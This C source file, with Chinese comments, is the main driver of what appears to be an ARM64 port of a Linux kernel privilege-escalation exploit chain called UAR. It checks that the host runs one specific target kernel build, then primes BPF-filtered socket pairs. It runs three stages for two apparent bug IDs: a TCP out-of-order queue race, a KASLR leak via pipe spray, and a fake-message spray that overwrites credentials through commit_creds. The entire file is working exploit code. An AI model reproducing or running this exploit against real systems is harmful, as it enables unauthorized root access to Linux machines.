/* main.c — UAR ARM64 移植主入口（V4bel/UAR 三阶段链）
 * 用法：uar419 [143204|143466|both]（默认 both）
 *
 * 流程：热滤波器 + aux pair 预置 L → race（fill_ofo_queue）
 *       → leak（pipe spray + MSG_PEEK → KASLR）
 *       → land（fake msg spray + stale purge → commit_creds）
 */
#include "uar.h"
#include <sys/utsname.h>
#include <linux/filter.h>

struct uar_state g_state;

static void gate_check(void)
{
    char buf[512];
    struct utsname u;
    if (syscall(63 /*__NR_uname*/, &u) == 0) {
        if (strncmp(u.release, TARGET_UNAME, strlen(TARGET_UNAME)) != 0) {
            UAR_LOG("门控拒绝: release=%s ≠ %s", u.release, TARGET_UNAME);
            exit(1);
        }
        if (!strstr(u.version, TARGET_BUILD_HOST)) {
            UAR_LOG("门控拒绝: version 不含 %s", TARGET_BUILD_HOST);
            exit(1);
        }
    }
    FILE *f = fopen("/proc/sys/kernel/sched_child_runs_first", "r");
    if (f) fclose(f);
    UAR_LOG("门控 PASS: %s @ %s", u.release, u.machine);
    (void)buf;
}

/* 预置 aux pair 并发 L(80)（被热滤波器丢弃，race 后靠重传补回） */
static int prepare_aux(const struct sock_filter *filter)
{
    unsigned char lost[80];
    int queued = 0;

    if (uar_make_aux_pair(filter, NULL) != 0) {
        UAR_LOG("aux pair 建立失败");
        return -1;
    }
    memset(lost, 'L', sizeof(lost));
    for (;;) {
        ssize_t n = send(g_aux_tx, lost, sizeof(lost),
                         MSG_DONTWAIT | MSG_NOSIGNAL);
        if (n == (ssize_t)sizeof(lost))
            break;
        if (n < 0 && (errno == EINTR || errno == EAGAIN))
            continue;
        UAR_LOG("aux L 发送失败: %s", strerror(errno));
        return -1;
    }
    /* 验证 L 确实被 BPF 丢弃 */
    if (ioctl(g_aux_rx, FIONREAD, &queued) != 0 || queued != 0) {
        UAR_LOG("aux L 滤波器状态异常 (queued=%d)", queued);
        return -1;
    }
    UAR_LOG("aux pair 就绪，L 已被滤波器丢弃");
    return 0;
}

int main(int argc, char **argv)
{
    const char *mode = (argc > 1) ? argv[1] : "both";

    memset(&g_state, 0, sizeof(g_state));
    g_state.cpu_count = sysconf(_SC_NPROCESSORS_ONLN);
    gate_check();

    UAR_LOG("UAR 启动 mode=%s cpus=%d", mode, g_state.cpu_count);
    UAR_LOG("偏移表: ofo_q=%#x ooo_last=%#x pinet6=%#x sk_data_ready=%#x",
            UAR_OFF_TCP_SOCK__OUT_OF_ORDER_QUEUE, UAR_OFF_TCP_SOCK__OOO_LAST_SKB,
            UAR_OFF_INET_SOCK__PINET6, UAR_OFF_SOCK__SK_DATA_READY);

    struct sock_filter *filter = uar_build_hot_filter();
    if (!filter) {
        UAR_LOG("热滤波器构造失败");
        return 1;
    }
    if (prepare_aux(filter) < 0) {
        free(filter);
        return 1;
    }

    if (!strcmp(mode, "143204") || !strcmp(mode, "both")) {
        if (uar_trigger_143204() < 0) {
            UAR_LOG("143204 race 失败");
            goto out;
        }
        if (uar_leak_kaslr() < 0) {
            UAR_LOG("leak 失败");
            goto out;
        }
        uar_land_cred();
    }
    if (!strcmp(mode, "143466") || !strcmp(mode, "both"))
        uar_trigger_143466();

    UAR_LOG("结束 stage=%d（1=已触发 2=已泄露 3=已落地）", g_state.stage);
out:
    free(filter);
    return g_state.stage == 3 ? 0 : 1;
}
